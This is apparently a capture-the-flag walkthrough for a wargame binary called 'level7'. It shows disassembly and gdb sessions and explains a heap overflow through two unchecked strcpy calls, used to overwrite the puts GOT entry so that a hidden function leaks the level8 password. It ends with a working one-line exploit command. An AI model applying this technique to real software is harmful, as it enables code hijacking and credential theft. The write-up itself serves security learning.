# Assembly Analysis for level7

## 1. `main` Function — Building Two Heap Structures

```assembly
0x08048521 <+0>:    push   ebp
0x08048522 <+1>:    mov    ebp,esp
0x08048524 <+3>:    and    esp,0xfffffff0
0x08048527 <+6>:    sub    esp,0x20
0x0804852a <+9>:    mov    DWORD PTR [esp],0x8
0x08048531 <+16>:   call   0x80483f0 <malloc@plt>
0x08048536 <+21>:   mov    DWORD PTR [esp+0x1c],eax
0x0804853a <+25>:   mov    eax,DWORD PTR [esp+0x1c]
0x0804853e <+29>:   mov    DWORD PTR [eax],0x1
0x08048544 <+35>:   mov    DWORD PTR [esp],0x8
0x0804854b <+42>:   call   0x80483f0 <malloc@plt>
0x08048550 <+47>:   mov    edx,eax
0x08048552 <+49>:   mov    eax,DWORD PTR [esp+0x1c]
0x08048556 <+53>:   mov    DWORD PTR [eax+0x4],edx
0x08048559 <+56>:   mov    DWORD PTR [esp],0x8
0x08048560 <+63>:   call   0x80483f0 <malloc@plt>
0x08048565 <+68>:   mov    DWORD PTR [esp+0x18],eax
0x08048569 <+72>:   mov    eax,DWORD PTR [esp+0x18]
0x0804856d <+76>:   mov    DWORD PTR [eax],0x2
0x08048573 <+82>:   mov    DWORD PTR [esp],0x8
0x0804857a <+89>:   call   0x80483f0 <malloc@plt>
0x0804857f <+94>:   mov    edx,eax
0x08048581 <+96>:   mov    eax,DWORD PTR [esp+0x18]
0x08048585 <+100>:  mov    DWORD PTR [eax+0x4],edx
```

- Two small "tag + pointer" structures are built on the heap, each from two
  separate `malloc(8)` calls:
  ```c
  struct { int tag; char *buf; } a = { 1, malloc(8) };
  struct { int tag; char *buf; } b = { 2, malloc(8) };
  ```
- `a.buf` and `b.buf` are the destinations that `argv[1]` and `argv[2]` will
  be copied into — and, importantly, the **pointer value itself** (`b.buf`)
  lives in memory that can potentially be reached by overflowing `a.buf`.

## 2. `main` Function — The Two `strcpy()` Calls and File Read

```assembly
0x08048588 <+103>:  mov    eax,DWORD PTR [ebp+0xc]
0x0804858b <+106>:  add    eax,0x4
0x0804858e <+109>:  mov    eax,DWORD PTR [eax]
0x08048590 <+111>:  mov    edx,eax
0x08048592 <+113>:  mov    eax,DWORD PTR [esp+0x1c]
0x08048596 <+117>:  mov    eax,DWORD PTR [eax+0x4]
0x08048599 <+120>:  mov    DWORD PTR [esp+0x4],edx
0x0804859d <+124>:  mov    DWORD PTR [esp],eax
0x080485a0 <+127>:  call   0x80483e0 <strcpy@plt>
0x080485a5 <+132>:  mov    eax,DWORD PTR [ebp+0xc]
0x080485a8 <+135>:  add    eax,0x8
0x080485ab <+138>:  mov    eax,DWORD PTR [eax]
0x080485ad <+140>:  mov    edx,eax
0x080485af <+142>:  mov    eax,DWORD PTR [esp+0x18]
0x080485b3 <+146>:  mov    eax,DWORD PTR [eax+0x4]
0x080485b6 <+149>:  mov    DWORD PTR [esp+0x4],edx
0x080485ba <+153>:  mov    DWORD PTR [esp],eax
0x080485bd <+156>:  call   0x80483e0 <strcpy@plt>
0x080485c2 <+161>:  mov    edx,0x80486e9
0x080485c7 <+166>:  mov    eax,0x80486eb
0x080485cc <+171>:  mov    DWORD PTR [esp+0x4],edx
0x080485d0 <+175>:  mov    DWORD PTR [esp],eax
0x080485d3 <+178>:  call   0x8048430 <fopen@plt>
0x080485d8 <+183>:  mov    DWORD PTR [esp+0x8],eax
0x080485dc <+187>:  mov    DWORD PTR [esp+0x4],0x44
0x080485e4 <+195>:  mov    DWORD PTR [esp],0x8049960
0x080485eb <+202>:  call   0x80483c0 <fgets@plt>
0x080485f0 <+207>:  mov    DWORD PTR [esp],0x8048703
0x080485f7 <+214>:  call   0x8048400 <puts@plt>
0x080485fc <+219>:  mov    eax,0x0
0x08048601 <+224>:  leave
0x08048602 <+225>:  ret
```

- `strcpy(a.buf, argv[1])` — copies `argv[1]` into the first structure's
  buffer, **no length check** (same class of bug as `level6`'s `strcpy`).
- `strcpy(b.buf, argv[2])` — copies `argv[2]` into the second structure's
  buffer, also unchecked.
- `fopen("/home/user/level8/.pass", "r")`:
  ```text
  (gdb) x/s 0x80486e9  → "r"
  (gdb) x/s 0x80486eb  → "/home/user/level8/.pass"
  ```
- `fgets()` reads the file's contents into a global variable (at `0x8049960`,
  later identified as `c`).
- The function ends with `puts("~~")` and returns — **the password that was
  just read into `c` is never printed** in the normal flow.

## 3. A Hidden Function: `m`

```text
(gdb) info function
...
0x080484f4  m     <-- never called anywhere in the program
```

```assembly
0x080484f4 <+0>:    push   ebp
0x080484f5 <+1>:    mov    ebp,esp
0x080484f7 <+3>:    sub    esp,0x18
0x080484fa <+6>:    mov    DWORD PTR [esp],0x0
0x08048501 <+13>:   call   0x80483d0 <time@plt>
0x08048506 <+18>:   mov    edx,0x80486e0
0x0804850b <+23>:   mov    DWORD PTR [esp+0x8],eax
0x0804850f <+27>:   mov    DWORD PTR [esp+0x4],0x8049960
0x08048517 <+35>:   mov    DWORD PTR [esp],edx
0x0804851a <+38>:   call   0x80483b0 <printf@plt>
0x0804851f <+43>:   leave
0x08048520 <+44>:   ret
```

- `m` calls `time()`, then `printf()` with the current time **and the same
  global variable `0x8049960`** that holds the contents read by `fgets()` —
  i.e. the `level8` password.
- **Goal:** get `m` executed instead of the normal flow, to leak that
  variable.

## 4. Target: Overwrite `puts`'s GOT Entry With `m`

As in `level5`, the plan is to redirect a GOT entry so a normal call ends up
executing `m` instead.

```text
(gdb) info function puts
0x08048400  puts@plt

(gdb) x/i 0x08048400
0x8048400 <puts@plt>: jmp DWORD PTR ds:0x8049928
```

- The GOT entry for `puts` lives at `0x08049928` — this is the write target.

```text
(gdb) info function m
0x080484f4  m
```

- `0x080484f4` is the value to write into that GOT entry.

## 5. Why Two Arguments Are Needed

- `argv[1]` only overflows into the small heap buffer it's copied into — on
  its own, that's not far enough to directly reach EIP or the GOT.
- However, the **second structure's pointer** (`b.buf`, the destination used
  by the *second* `strcpy()` for `argv[2]`) sits in memory reachable by
  overflowing the first buffer.
- This enables a **two-stage write**:
  1. Overflow `argv[1]`'s destination far enough to overwrite `b.buf`
     itself, replacing it with the GOT address of `puts`.
  2. The second `strcpy(b.buf, argv[2])` then writes `argv[2]`'s contents —
     the address of `m` — directly into the (now redirected) `puts` GOT
     entry.

## 6. Finding the Offset

```text
$ gdb level7
(gdb) r 'AAAABBBBCCCCDDDD...zzzz'
Program received signal SIGSEGV, Segmentation fault.
0xb7eb8aa8 in ?? () from /lib/i386-linux-gnu/libc.so.6
```

- EIP itself was **not** overwritten by the pattern (still inside libc), so
  the crash points elsewhere.

```text
(gdb) i r
eax   0x46464646
edx   0x46464646
```

- `eax`/`edx` hold `0x46464646` ("FFFF"), showing that part of the pattern
  overwrote the **second structure's pointer** (`b.buf`), not EIP.

```text
$ ./get_offset.py 46
F => offset = 20
```

- The pointer to overwrite sits at **offset 20** in `argv[1]`.

## 7. Building the Exploit

```text
$ ./level7 $(python -c 'print "a"*20+"\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
```

- `argv[1]` = `"a"*20` (padding) + `\x28\x99\x04\x08` (GOT address of
  `puts`, little-endian) — overwrites `b.buf` with the GOT address.
- `argv[2]` = `\xf4\x84\x04\x08` (address of `m`, little-endian) — written
  by the second `strcpy()` into the now-redirected destination, i.e. into
  the `puts` GOT entry.

## Conclusion

`level7` reads the `level8` password into a global variable but never
prints it directly — unless the hidden function `m` runs instead of the
normal flow. Because the first `strcpy()` overflow only reaches heap memory
belonging to a second structure, a two-stage write is used: the first
argument overwrites the second structure's destination pointer with the GOT
address of `puts`, and the second argument is then written by the second
`strcpy()` straight into that GOT entry as the address of `m`. The final
`puts("~~")` call is thereby redirected to `m`, which prints the time and
the leaked `level8` password.

**Exploit:**
```bash
./level7 $(python -c 'print "a"*20+"\x28\x99\x04\x08"') $(python -c 'print "\xf4\x84\x04\x08"')
```
